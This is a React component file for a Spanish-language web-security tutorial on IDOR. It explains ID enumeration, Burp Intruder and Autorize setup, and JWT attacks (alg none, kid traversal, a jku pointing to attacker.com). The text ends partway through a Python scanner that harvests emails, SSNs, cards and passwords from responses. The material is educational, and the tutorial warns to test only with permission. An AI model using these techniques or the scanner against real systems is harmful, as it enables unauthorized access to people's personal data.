// frontend/src/components/Hackademy/pages/IDOR.jsx
import React, { useState } from 'react';
import './pages.css';

const IDOR = () => {
  const [copied, setCopied] = useState('');

  const handleCopy = (text, id) => {
    navigator.clipboard.writeText(text);
    setCopied(id);
    setTimeout(() => setCopied(''), 2000);
  };

  return (
    <div className="tutorial-page">
      {/* Header */}
      <header className="tutorial-header">
        <div className="breadcrumb">
          <a href="/hackademy">Hackademy</a> &gt; Web &gt; IDOR
        </div>
        <h1 className="tutorial-title">IDOR - Insecure Direct Object References</h1>
        <p className="tutorial-subtitle">
          Explotación de referencias directas a objetos para acceso no autorizado a datos
        </p>
        <div className="tutorial-meta">
          <span>🕒 14 min lectura</span>
          <span>👤 @y3rm4n</span>
          <span>🏷️ Web, Autorización, Control de Acceso, API Security</span>
        </div>
      </header>

      {/* Contenido principal */}
      <main className="tutorial-content">
        
        <div className="warning-box">
          <strong>⚠️ ADVERTENCIA LEGAL:</strong> Solo prueba vulnerabilidades IDOR en sistemas 
          que tengas permiso explícito para testear. Acceder a datos de otros usuarios sin 
          autorización es ilegal y puede tener consecuencias legales graves.
        </div>

        {/* METÁFORA INICIAL */}
        <h2>🧠 Entendiendo IDOR con una metáfora</h2>
        <p>
          Imagina que vas a un <strong>hospital</strong> y en recepción te dan una pulsera de identificación con tu 
          número de paciente: <strong>PAC-12345</strong>. Esta pulsera te permite acceder a tu historial médico, 
          resultados de análisis y datos personales.
        </p>
        <p>
          Ahora, en el hospital hay un <strong>terminal de autoservicio</strong> donde puedes consultar tu información 
          simplemente introduciendo tu número de paciente. El sistema te muestra todos tus datos sin pedir 
          ninguna contraseña adicional.
        </p>
        <p>
          El problema es que si decides probar a introducir <strong>PAC-12346</strong> (el número del paciente de al lado), 
          el sistema te muestra <strong>todos sus datos personales</strong> sin ninguna verificación. 
          ¡Acabas de explotar un IDOR!
        </p>
        <p>
          El hospital asumió que como tú tenías la pulsera con tu número, solo consultarías tu propia información, 
          pero nunca verificó que el número introducido en el terminal correspondiera realmente a la persona que 
          estaba usando el terminal.
        </p>

        <div className="note-box">
          <strong>📌 Relación metáfora - realidad:</strong>
          <ul style={{ marginTop: '0.5rem' }}>
            <li><strong>Hospital</strong> → Aplicación web / API</li>
            <li><strong>Pulsera con número de paciente</strong> → Sesión de usuario / Cookie de autenticación</li>
            <li><strong>Número de paciente (PAC-12345)</strong> → ID del recurso (user_id, file_id, document_id)</li>
            <li><strong>Terminal de autoservicio</strong> → Endpoint de API (/api/users/123, /download?file=456)</li>
            <li><strong>Datos del paciente</strong> → Información sensible (emails, documentos, fotos)</li>
            <li><strong>Probar PAC-12346</strong> → Cambiar el ID en la URL/parámetro</li>
            <li><strong>Ver datos del vecino</strong> → Acceso no autorizado a recursos de otro usuario</li>
            <li><strong>Falta de verificación</strong> → Ausencia de controles de acceso server-side</li>
          </ul>
        </div>

        <h2>¿Qué es IDOR?</h2>
        <p>
          IDOR (Insecure Direct Object Reference) es una vulnerabilidad de control de acceso 
          que ocurre cuando una aplicación proporciona acceso directo a objetos (archivos, 
          datos, registros) basándose en la entrada del usuario, sin verificar adecuadamente 
          los permisos.
        </p>
        <p>
          En términos simples: la aplicación confía en que el usuario solo va a acceder a 
          objetos que le pertenecen, pero no verifica que realmente sea así en el servidor.
        </p>

        <div className="note-box">
          <strong>🎯 Impacto de IDOR:</strong>
          <ul>
            <li>Acceso a datos de otros usuarios (fotos, mensajes, documentos)</li>
            <li>Modificación de información de otras cuentas</li>
            <li>Eliminación de recursos ajenos</li>
            <li>Escalada de privilegios horizontal (mismo nivel) y vertical (mayor privilegio)</li>
            <li>Exposición de información sensible (PII - Personally Identifiable Information)</li>
            <li>Violación de regulaciones (GDPR, HIPAA, PCI-DSS)</li>
          </ul>
        </div>

        <h2>Tipos de IDOR</h2>

        <div className="tutorial-table">
          <table>
            <thead>
              <tr>
                <th>Tipo</th>
                <th>Descripción</th>
                <th>Ejemplo</th>
                <th>Severidad</th>
              </tr>
            </thead>
            <tbody>
              <tr>
                <td><strong>Horizontal</strong></td>
                <td>Acceso a recursos de usuarios del mismo nivel</td>
                <td>Usuario normal accede a datos de otro usuario normal</td>
                <td>Alta</td>
              </tr>
              <tr>
                <td><strong>Vertical</strong></td>
                <td>Acceso a recursos de usuarios con mayores privilegios</td>
                <td>Usuario normal accede a panel de administración</td>
                <td>Crítica</td>
              </tr>
              <tr>
                <td><strong>Direct Reference</strong></td>
                <td>Referencia directa a objetos internos</td>
                <td>/download?file=invoice_123.pdf</td>
                <td>Alta</td>
              </tr>
              <tr>
                <td><strong>Indirect Reference</strong></td>
                <td>Referencia a través de IDs o hashes</td>
                <td>/profile?user=7342</td>
                <td>Media-Alta</td>
              </tr>
              <tr>
                <td><strong>Mass Assignment</strong></td>
                <td>Modificación de campos no destinados al usuario</td>
                <td>POST /user {"{"}"role": "admin"{"}"}</td>
                <td>Crítica</td>
              </tr>
              <tr>
                <td><strong>BOLA</strong></td>
                <td>Broken Object Level Authorization (API)</td>
                <td>API sin validación de permisos por objeto</td>
                <td>Crítica</td>
              </tr>
            </tbody>
          </table>
        </div>

        <h2>Ejemplos Comunes de IDOR</h2>

        <h3>1. IDOR en URLs con IDs numéricos</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Ejemplo básico: IDs incrementales</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('https://example.com/view_profile?user_id=123\nhttps://example.com/download?file_id=456\nhttps://api.example.com/users/789/documents', 'code1')}
            >
              {copied === 'code1' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# URLs vulnerables típicas:

# Perfil de usuario
https://example.com/view_profile?user_id=123
# Cambiar a 124, 125, etc. y ver si accedes a otros perfiles

# Descarga de archivos
https://example.com/download?file_id=456
https://example.com/getfile?doc=789.pdf

# APIs REST
https://api.example.com/users/789/documents
https://api.example.com/invoices/101112

# Parámetros en POST
POST /update_profile
Content-Type: application/json
{"user_id": 123, "name": "Nuevo Nombre"}

# Cambiar user_id a otro número y ver si se actualiza otro perfil

# Eliminación de recursos
DELETE /api/messages/456
# Cambiar ID y eliminar mensajes de otros

# Ejemplo real encontrado en bug bounties:
# GET /api/v1/orders/12345
# Cambiar a /api/v1/orders/12346 → ver pedidos de otros clientes`}
          </code></pre>
        </div>

        <h3>2. IDOR con UUIDs/Hashes</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>IDs no secuenciales pero aún vulnerables</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('https://example.com/file/a1b2c3d4-e5f6-7890-abcd-ef1234567890\nhttps://example.com/share?token=5f4dcc3b5aa765d61d8327deb882cf99', 'code2')}
            >
              {copied === 'code2' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Aunque no sean secuenciales, pueden ser predecibles o enumerables

# UUIDs versión 1 (basados en timestamp)
https://example.com/file/123e4567-e89b-12d3-a456-426614174000
# Contienen timestamp → pueden ser predecibles

# Hashes MD5 (32 caracteres)
https://example.com/share?token=5f4dcc3b5aa765d61d8327deb882cf99
# Si el input es conocido: "password" -> 5f4dcc3b5aa765d61d8327deb882cf99

# Hashes cortos (ID de YouTube)
https://example.com/watch?v=dQw4w9WgXcQ
# Cambiar último carácter: dQw4w9WgXcR

# Tokens de reset de contraseña
https://example.com/reset?token=ABC123XYZ
# Si son secuenciales: ABC123XYZ -> ABC123XYA

# IDs ofuscados (Base64, hex, etc.)
https://example.com/user/MTIzNDU=  # Base64 de "12345"
https://example.com/doc/0x3039     # Hex de "12345"
https://example.com/file/MTIzNDU  # Base64 sin padding

# Ejemplo real: 
# /api/users/eyJpZCI6MTIzfQ==  # Base64 de {"id":123}
# Decodificar, modificar, recodificar`}
          </code></pre>
        </div>

        <h2>Detección de IDOR</h2>

        <h3>1. Técnicas Manuales</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Metodología paso a paso para detectar IDOR</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('# 1. Identificar parámetros de objeto\n# 2. Crear múltiples cuentas\n# 3. Probar valores diferentes\n# 4. Analizar respuestas', 'code3')}
            >
              {copied === 'code3' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# METODOLOGÍA COMPLETA PARA DETECTAR IDOR:

## 1. IDENTIFICAR PARÁMETROS QUE REFERENCIAN OBJETOS:
   - user_id, id, uid, account_id, customer_id
   - file_id, doc_id, document_id, attachment_id
   - order_id, transaction_id, invoice_id
   - message_id, post_id, comment_id, thread_id
   - profile_id, account_number, reference
   - Cualquier parámetro que parezca un identificador único

## 2. CREAR MÚLTIPLES CUENTAS DE USUARIO:
   - UserA (normal) - ID 1001
   - UserB (normal) - ID 1002  
   - UserC (admin) - ID 1
   - UserD (no autenticado)

## 3. PROBAR DIFERENTES VALORES:
   # Incrementar/decrementar
   /user/1001 -> /user/1002, /user/1003, /user/999
   
   # Valores límite
   /user/0, /user/-1, /user/9999999
   
   # IDs conocidos
   /user/1 (admin), /user/500 (otro usuario)
   
   # UUIDs similares
   /file/a1b2c3d4... -> /file/a1b2c3d5...
   
   # Formato diferente
   /user/1001 -> /user/1001.json, /user/1001?format=json

## 4. ANALIZAR RESPUESTAS:
   # 200 OK con datos de otro usuario → IDOR CONFIRMADO
   # 200 OK con datos diferentes → investigar
   # 403 Forbidden → probablemente protegido
   # 404 Not Found → ID no existe
   # 302 Redirect → puede indicar redirección a login
   # 500 Internal Error → posible error de validación

## 5. PROBAR MÉTODOS HTTP ALTERNATIVOS:
   GET /api/users/1001    # Leer
   PUT /api/users/1001    # Modificar
   DELETE /api/users/1001 # Eliminar
   PATCH /api/users/1001  # Actualizar parcialmente`}
          </code></pre>
        </div>

        <h3>2. Burp Suite para IDOR</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Configuración de Burp Intruder para IDOR</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('GET /api/users/§123§/profile HTTP/1.1', 'code4')}
            >
              {copied === 'code4' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# CONFIGURAR BURP INTRUDER PARA IDOR:

## 1. INTERCEPTAR PETICIÓN VULNERABLE
GET /api/users/123/profile HTTP/1.1
Host: example.com
Cookie: session=abc123

## 2. ENVIAR A INTRUDER (Ctrl+I)
## 3. POSICIONAR PAYLOAD EN EL ID:
GET /api/users/§123§/profile HTTP/1.1

## 4. CONFIGURAR PAYLOADS:
   # Tipo: Numbers
   # Desde: 1
   # Hasta: 1000
   # Paso: 1
   
   # O usar payloads personalizados:
   # Cargar lista de IDs desde archivo
   # Generar con Python: [1,2,3,4,5]

## 5. AÑADIR GREP - EXTRACT PARA DATOS SENSIBLES:
   # En "Grep - Extract" configurar:
   "email": "(.*?)"
   "phone": "(.*?)"
   "ssn": "(.*?)"
   "address": "(.*?)"
   "credit_card": "(.*?)"
   <title>(.*?)</title>

## 6. CONFIGURAR OPCIONES DE ATAQUE:
   # Resource pool: máximo 5 threads (evitar DoS)
   # Timeout: 5000ms
   # Retry on failure: 2

## 7. FILTRAR RESULTADOS:
   # Status code 200
   # Length diferente a la respuesta original
   # Palabras clave en respuestas
   # Tiempo de respuesta (timing attacks)

## 8. ATAQUE CLUSTER BOMB (MÚLTIPLES PARÁMETROS):
GET /api/users/§123§/documents/§456§ HTTP/1.1
   # Payload set 1: user_ids
   # Payload set 2: document_ids`}
          </code></pre>
        </div>

        <h2>Explotación Avanzada de IDOR</h2>

        <h3>1. IDOR en APIs REST/GraphQL</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>IDOR en APIs modernas</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('GET /api/v1/users/123\nPUT /api/v1/users/456\nDELETE /api/v1/invoices/789\nPOST /graphql {"query":"{user(id:\\"123\\"){email}}"}', 'code5')}
            >
              {copied === 'code5' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# APIs REST - MÉTODOS COMUNES
GET /api/v1/users/123              # Leer datos
GET /api/v1/users/123/orders        # Recursos relacionados
PUT /api/v1/users/456               # Modificar datos
PATCH /api/v1/users/789             # Actualizar parcialmente
DELETE /api/v1/invoices/789         # Eliminar recursos
POST /api/v1/messages               # Crear con ID en body

# GraphQL IDOR
POST /graphql HTTP/1.1
Content-Type: application/json

{
  "query": "query { user(id: \"123\") { email password creditCard } }"
}

# Cambiar el ID en la query:
{
  "query": "query { user(id: \"124\") { email password creditCard } }"
}

# GraphQL con fragmentos y alias (para múltiples IDs)
{
  "query": "query { 
    user1: user(id: \"123\") { email }
    user2: user(id: \"124\") { email }
    user3: user(id: \"125\") { email }
  }"
}

# Batch requests (API que acepta lotes)
POST /api/batch
Content-Type: application/json

[
  {"method": "GET", "path": "/users/123"},
  {"method": "GET", "path": "/users/124"},
  {"method": "GET", "path": "/users/125"}
]

# APIs con versionado
GET /api/v2/accounts/12345
GET /api/v3/profiles/67890

# APIs con filtros (puede exponer datos)
GET /api/users?filter=id:123
GET /api/users?where={"id":123}`}
          </code></pre>
        </div>

        <h3>2. IDOR con JWT y Tokens</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>IDOR en aplicaciones con JWT</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyX2lkIjoxMjMsInJvbGUiOiJ1c2VyIn0.ABC123', 'code6')}
            >
              {copied === 'code6' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# JWT típico en header:
Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyX2lkIjoxMjMsInJvbGUiOiJ1c2VyIn0.ABC123

# Decodificar (jwt.io o base64):
{
  "typ": "JWT",
  "alg": "HS256"
}
{
  "user_id": 123,
  "role": "user",
  "iat": 1516239022
}

# POSIBLES ATAQUES:

## 1. MODIFICAR USER_ID SIN VERIFICACIÓN
# Si la app no verifica firma o usa algoritmo "none"
# Cambiar payload:
{
  "user_id": 1,      # Admin ID
  "role": "admin"
}
# Firmar con algoritmo "none" (alg: none)

## 2. JWT CON ALGORITMO "NONE"
{
  "alg": "none",
  "typ": "JWT"
}
# Token: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyX2lkIjoxfQ.

## 3. ATAQUE KID (KEY ID)
# Header original:
{
  "alg": "HS256",
  "typ": "JWT",
  "kid": "key123"
}
# Cambiar a path traversal:
{
  "alg": "HS256",
  "typ": "JWT",
  "kid": "../../../../dev/null"
}
# Firmar con clave vacía

## 4. JWKS SPOOFING
# Si el header contiene jku (JWKS URL):
{
  "alg": "RS256",
  "typ": "JWT",
  "jku": "https://example.com/.well-known/jwks.json"
}
# Cambiar a tu servidor malicioso:
{
  "alg": "RS256",
  "typ": "JWT",
  "jku": "https://attacker.com/jwks.json"
}

## 5. ENDPOINTS QUE IGNORAN JWT
GET /api/users/123/profile  # Usa JWT para auth
GET /api/users/123/photos   # Puede no validar el user_id

# API que confía en JWT pero permite especificar ID:
GET /api/users/me           # Usa ID del JWT
GET /api/users/123          # Usa ID de URL (vulnerable si no valida)`}
          </code></pre>
        </div>

        <h3>3. IDOR en WebSockets</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>IDOR en conexiones WebSocket</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('{"action":"getMessages","chatId":123,"userId":456}\n{"type":"subscribe","channel":"user_notifications_123"}', 'code7')}
            >
              {copied === 'code7' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# COMUNICACIÓN WEBSOCKET TÍPICA:

## Mensaje del cliente (chat):
{
  "action": "getMessages",
  "chatId": 123,
  "userId": 456,
  "limit": 50
}

## Modificar parámetros:
{
  "action": "getMessages",
  "chatId": 124,  # Otro chat
  "userId": 456
}

## Notificaciones en tiempo real:
{
  "type": "subscribe",
  "channel": "user_notifications_123"
}
# Cambiar a: "user_notifications_124"

## Documentos compartidos:
{
  "event": "viewDocument",
  "docId": "a1b2c3d4",
  "accessToken": "xyz789"
}
# Cambiar docId a otro valor

## Juegos multijugador:
{
  "cmd": "joinRoom",
  "roomId": "private_789",
  "playerId": "player123"
}
# Probar roomId: private_790, private_791

## Streaming de datos:
{
  "stream": "user_activity",
  "targetId": 12345,
  "duration": 60
}
# Cambiar targetId

## HERRAMIENTAS PARA TESTEAR WEBSOCKETS:
# - Burp Suite WebSockets tab
# - OWASP ZAP WebSocket addon
# - wscat (Node.js CLI tool)
# - Chrome DevTools → Network → WS
# - Firefox Developer Tools → WebSocket

## EJEMPLO CON WSCAT:
wscat -c wss://example.com/chat
Connected (press CTRL+C to quit)
> {"action":"getMessages","chatId":123,"userId":456}
< {"messages":[...]}
> {"action":"getMessages","chatId":124,"userId":456}
< {"messages":[...]}  # IDOR si ves mensajes de otro chat`}
          </code></pre>
        </div>

        <h2>Bypass de Protecciones Comunes</h2>

        <div className="tutorial-table">
          <table>
            <thead>
              <tr>
                <th>Protección</th>
                <th>Descripción</th>
                <th>Técnicas de Bypass</th>
              </tr>
            </thead>
            <tbody>
              <tr>
                <td><strong>UUIDs</strong></td>
                <td>Identificadores únicos no secuenciales</td>
                <td>Analizar versión de UUID (v1 predecible), enumerar de otras fuentes, patrones de generación</td>
              </tr>
              <tr>
                <td><strong>Hashes</strong></td>
                <td>IDs ofuscados con funciones hash</td>
                <td>Rainbow tables, hash cracking, predecir inputs comunes (email, username)</td>
              </tr>
              <tr>
                <td><strong>Referencias indirectas</strong></td>
                <td>Mapeo interno de IDs (ej: /doc/abc → id=123)</td>
                <td>Fuerza bruta del mapeo, timing attacks, errores que revelen el mapeo</td>
              </tr>
              <tr>
                <td><strong>Rate limiting</strong></td>
                <td>Límite de solicitudes por tiempo</td>
                <td>Slow attacks (1 request cada X segundos), múltiples IPs (rotación), distributed testing</td>
              </tr>
              <tr>
                <td><strong>CSRF tokens</strong></td>
                <td>Tokens de protección CSRF</td>
                <td>Obtener token válido de otra solicitud, reutilizar token, bypass de referer</td>
              </tr>
              <tr>
                <td><strong>JWT validation</strong></td>
                <td>Verificación de firma JWT</td>
                <td>Algorithm confusion, kid injection, jwks spoofing, weak secret</td>
              </tr>
            </tbody>
          </table>
        </div>

        <h3>1. Bypass de UUIDs</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Análisis y enumeración de UUIDs</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('import uuid\n# Analizar versión de UUID\nuuid.UUID("12345678-1234-5678-1234-567812345678").version', 'code8')}
            >
              {copied === 'code8' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# PYTHON PARA ANALIZAR Y GENERAR UUIDs
import uuid

# Analizar versión de UUID
my_uuid = uuid.UUID("12345678-1234-5678-1234-567812345678")
print(f"UUID version: {my_uuid.version}")

# UUID versión 1 (basado en timestamp + MAC)
print(uuid.uuid1())  
# Formato: time_low-time_mid-version_time_high-clock_seq-node
# Ej: 12345678-1234-11e8-1234-567812345678
# Los primeros 60 bits son timestamp → predecible

# UUID versión 3 (MD5 hash de namespace + nombre)
namespace = uuid.NAMESPACE_DNS
name = "user123"
print(uuid.uuid3(namespace, name))
# Determinístico: mismo namespace + nombre = mismo UUID

# UUID versión 4 (aleatorio - seguro)
print(uuid.uuid4())
# 122 bits aleatorios → difícil de adivinar

# UUID versión 5 (SHA-1 hash de namespace + nombre)
print(uuid.uuid5(uuid.NAMESPACE_DNS, "user123"))
# Determinístico como v3 pero con SHA-1

# ESTRATEGIAS DE ATAQUE:

## 1. Si son UUID v1 (basados en timestamp):
   # Obtener tu UUID y extraer timestamp
   # Calcular timestamps cercanos
   # Generar UUIDs con esos timestamps

## 2. Si son UUID v3/v5 (determinísticos):
   # Adivinar namespace (DNS, URL, OID)
   # Adivinar nombres comunes (user1, user2, admin)
   # Generar diccionario de posibles UUIDs

## 3. Fuerza bruta parcial:
   # Si el formato es conocido, brute forzar última parte
   # Ej: 12345678-1234-1234-1234-xxxxxxxxxxxx
   # Solo 48 bits a brute forzar (teóricamente posible con recursos)

## 4. Enumeración de fuentes alternativas:
   # Buscar UUIDs en:
   # - JavaScript frontend (código fuente)
   # - URLs de imágenes/cosas públicas
   # - Comentarios HTML
   # - Respuestas de API de otros endpoints

## HERRAMIENTAS:
# Burp Intruder con payloads de UUIDs
# Custom Python scripts con itertools
# wordlists específicas de UUIDs`}
          </code></pre>
        </div>

        <h3>2. Decodificar IDs Ofuscados</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Analizar y decodificar IDs ofuscados</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('echo "MTIzNDU=" | base64 -d\npython3 -c "print(bytes.fromhex(\'3132333435\'))"', 'code9')}
            >
              {copied === 'code9' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# IDs COMUNES Y CÓMO DECODIFICARLOS:

## 1. BASE64
echo "MTIzNDU=" | base64 -d
# Resultado: 12345

# Base64 URL-safe (sin =)
echo "MTIzNDU" | base64 -d 2>/dev/null
# Añadir padding: MTIzNDU= -> MTIzNDU=

# Base64 de JSON
echo "eyJpZCI6MTIzfQ==" | base64 -d
# Resultado: {"id":123}

## 2. HEXADECIMAL
echo "3132333435" | xxd -r -p
# Resultado: 12345

python3 -c "print(bytes.fromhex('3132333435'))"
# b'12345'

## 3. DECIMAL A ASCII
python3 -c "print(''.join(chr(int(c)) for c in ['49','50','51','52','53']))"
# Resultado: 12345

## 4. ROT13 / ROT5
# ROT5 para números (0-9)
echo "12345" | tr '0-9' '5-90-4'
# 67890
echo "67890" | tr '0-9' '5-90-4'
# 12345

## 5. HASH REVERSAL
# Si ID parece MD5: 5f4dcc3b5aa765d61d8327deb882cf99
# Usar:
# - crackstation.net
# - md5decrypt.net
# - hashcat con rockyou.txt

## 6. COMBINACIONES COMUNES
# Base64 de "admin": YWRtaW4=
# Hex de "admin": 61646d696e
# Base64 de hex: NjE2NDZkNjk2ZQ==

## 7. ID OFUSCADO COMPLEJO
# ID: YzJWaFptbDBhR0Z1Y0E9PQ==
# Decodificar capas:
echo "YzJWaFptbDBhR0Z1Y0E9PQ==" | base64 -d
# c2VhcmNoaW5nCg==
echo "c2VhcmNoaW5nCg==" | base64 -d
# searching

## HERRAMIENTAS ÚTILES:
# - CyberChef (https://gchq.github.io/CyberChef/)
# - Burp Decoder
# - base64decode.org
# - rapidtables.com/convert/number/hex-to-ascii.html`}
          </code></pre>
        </div>

        <h2>Automatización con Herramientas</h2>

        <h3>1. Param Miner (Burp Extension)</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Descubrir parámetros ocultos con Param Miner</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('Param Miner → Guess parameters → Guess GET parameters\nParam Miner → Guess parameters → Guess POST parameters', 'code10')}
            >
              {copied === 'code10' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# PARAM MINER (BURP EXTENSION)
# Autor: PortSwigger Research

## INSTALACIÓN:
# 1. Burp → Extender → BApp Store
# 2. Buscar "Param Miner"
# 3. Instalar

## FUNCIONALIDADES:

### 1. GUESS PARAMETERS
# Descubre parámetros que la aplicación podría aceptar
# Basado en diccionarios y aprendizaje

### 2. GUESS HEADERS
# Encuentra headers personalizados que la app acepta
# Útil para encontrar debug endpoints

### 3. PARAMETER BRUTEFORCING
# Prueba miles de nombres de parámetros comunes

## CÓMO USAR PARA IDOR:

# Paso 1: Interceptar petición con ID
GET /api/users/123/profile HTTP/1.1

# Paso 2: Click derecho → Extensions → Param Miner
# Seleccionar "Guess parameters" → "Guess GET parameters"

# Paso 3: Param Miner añadirá parámetros a la URL:
GET /api/users/123/profile?admin=true
GET /api/users/123/profile?debug=true  
GET /api/users/123/profile?test=true
GET /api/users/123/profile?user_id=123  # Parámetro duplicado

# Paso 4: Analizar respuestas
# Si algún parámetro cambia el comportamiento, podría revelar IDOR

## PARÁMETROS COMUNES QUE ACEPTAN IDs:
- id, user_id, uid, account_id
- file, doc, document, file_id
- invoice, order, transaction
- message, chat, conversation
- profile, account, customer
- owner, creator, author

## DICCIONARIOS PERSONALIZADOS:
# Añadir palabras específicas de la aplicación
# - nombres de módulos
# - nombres de características
# - términos de negocio`}
          </code></pre>
        </div>

        <h3>2. Autorize (Burp Extension)</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Detección automática de problemas de autorización</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('Autorize → Enable → Run with low privilege session → Compare responses', 'code11')}
            >
              {copied === 'code11' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# AUTORIZE (BURP EXTENSION)
# Detección automática de IDOR y problemas de autorización

## INSTALACIÓN:
# 1. Burp → Extender → BApp Store
# 2. Buscar "Autorize"
# 3. Instalar

## CONCEPTO:
# Reenvía automáticamente requests usando diferentes sesiones
# Compara respuestas para detectar fallos de autorización

## CONFIGURACIÓN PASO A PASO:

### 1. CREAR MÚLTIPLES USUARIOS
   # UserA (privilegios normales)
   # UserB (diferente nivel de acceso)
   # UserC (no autenticado)

### 2. CONFIGURAR SESIONES EN BURP
   # Project options → Sessions → Session Handling Rules
   # Crear regla para cada usuario:
   # - Rule name: "UserA Session"
   # - Scope: URL scope
   # - Action: Add Cookie: session=USERA_COOKIE

### 3. CONFIGURAR AUTORIZE
   # Abrir pestaña "Autorize"
   # Baseline request: UserA (privilegiado)
   # Test request: UserB (normal) o UserC (anon)
   # Enable → Intercept is ON

### 4. NAVEGAR COMO USUARIO PRIVILEGIADO
   # Mientras navegas como UserA (baseline)
   # Autorize automáticamente reenvía cada request como UserB
   # Compara respuestas en tiempo real

### 5. INTERPRETAR RESULTADOS
   # VERDE: mismas respuestas (protegido)
   # ROJO: respuestas diferentes (posible IDOR)
   # AMARILLO: pequeñas diferencias (investigar)

## EJEMPLO DE DETECCIÓN:
# Request original (UserA):
GET /api/users/123/profile HTTP/1.1
Response: 200 OK (datos de UserA)

# Reenvío automático (UserB):
GET /api/users/123/profile HTTP/1.1  
Response: 200 OK (datos de UserA)  # ¡IDOR DETECTADO!

## OPCIONES AVANZADAS:
# - Ignore parameters: uid, id (para evitar falsos positivos)
# - Regex filtering: ignorar patrones específicos
# - Auto-scan on new requests`}
          </code></pre>
        </div>

        <h3>3. Custom Scripts en Python</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Script Python completo para detectar IDOR</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('python3 idor_scanner.py https://example.com/api/users/123/profile "session=abc123" 1 1000', 'code12')}
            >
              {copied === 'code12' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`#!/usr/bin/env python3
"""
IDOR Vulnerability Scanner
Usage: python3 idor_scanner.py <url> <cookie> <start_id> <end_id>
Example: python3 idor_scanner.py "https://example.com/api/users/123/profile" "session=abc123" 1 1000
"""

import requests
import sys
import re
import json
import time
from urllib.parse import urlparse, parse_qs
from concurrent.futures import ThreadPoolExecutor, as_completed

class IDORScanner:
    def __init__(self, base_url, cookie, start_id, end_id, threads=10, delay=0.1):
        self.base_url = base_url
        self.cookies = self.parse_cookie(cookie)
        self.start_id = start_id
        self.end_id = end_id
        self.threads = threads
        self.delay = delay
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        # Patrones de datos sensibles
        self.sensitive_patterns = [
            (r'"email"\s*:\s*"([^"]+@[^"]+)"', 'email'),
            (r'"phone"\s*:\s*"(\+?[\d\s-]{10,})"', 'phone'),
            (r'"ssn"\s*:\s*"(\d{3}-\d{2}-\d{4})"', 'ssn'),
            (r'"credit_card"\s*:\s*"(\d{4}[- ]?\d{4}[- ]?\d{4}[- ]?\d{4})"', 'credit_card'),
            (r'"password"\s*:\s*"([^"]+)"', 'password'),
            (r'"address"\s*:\s*"([^"]+)"', 'address'),
            (r'<input[^>]*value="([^"]*)"[^>]*name="email"', 'html_email'),
            (r'class="user-email">([^<]+)<', 'html_user_email'),
            (r'"role"\s*:\s*"([^"]+)"', 'role'),
            (r'"admin"\s*:\s*(true|false)', 'is_admin'),
        ]
        
        # Extraer ID base de la URL
        self.base_pattern = self.extract_id_pattern()
        
    def parse_cookie(self, cookie_str):
        """Parse cookie string to dict"""
        cookies = {}
        for item in cookie_str.split(';'):
            item = item.strip()
            if '=' in item:
                key, value = item.split('=', 1)
                cookies[key] = value
        return cookies
    
    def extract_id_pattern(self):
        """Extract the ID pattern from URL"""
        # Buscar números en la URL
        match = re.search(r'/(\d+)(?:/|$|\?)', self.base_url)
        if match:
            return match.group(1)
        return None
    
    def build_url(self, new_id):
        """Replace ID in URL with new value"""
        if self.base_pattern:
            return self.base_url.replace(self.base_pattern, str(new_id))
        return self.base_url
    
    def check_sensitive_data(self, response_text):
        """Check for sensitive data in response"""
        findings = []
        for pattern, data_type in self.sensitive_patterns:
            matches = re.findall(pattern, response_text, re.IGNORECASE)
            for match in matches[:3]:  # Limit to first 3 matches
                findings.append({
                    'type': data_type,
                    'value': match[:50] + '...' if len(str(match)) > 50 else match
                })
        return findings
    
    def test_id(self, id_value):
        """Test a single ID value"""
        time.sleep(self.delay)  # Rate limiting
        url = self.build_url(id_value)
        
        try:
            response = self.session.get(url, cookies=self.cookies, timeout=5)
            
            result = {
                'id': id_value,
                'url': url,
                'status': response.status_code,
                'length': len(response.text),
                'sensitive': [],
                'success': False
            }
            
            # Check for successful access (200 OK)
            if response.status_code == 200:
                sensitive = self.check_sensitive_data(response.text)
                if sensitive:
